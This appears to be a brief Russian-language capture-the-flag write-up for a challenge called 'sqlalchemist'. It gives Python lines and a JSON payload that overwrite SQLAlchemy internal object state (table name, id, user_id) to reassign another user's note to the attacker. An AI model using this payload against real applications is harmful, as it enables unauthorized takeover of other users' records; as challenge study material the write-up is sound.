# sqlalchemist

Идея: редачим ключ объекта -> переассайниваем заметку на себя.

Решение:

```
file._sa_instance_state.mapper.mapped_table.name = 'note'
file.__dict__['id'] = 1
file.__dict__['user_id'] = "2"
```

Или же в виде payload'а:

```
{"__dict__":{"id":1},"user_id":"2","_sa_instance_state":{"mapper":{"mapped_table":{"name":"note"}}}}
```
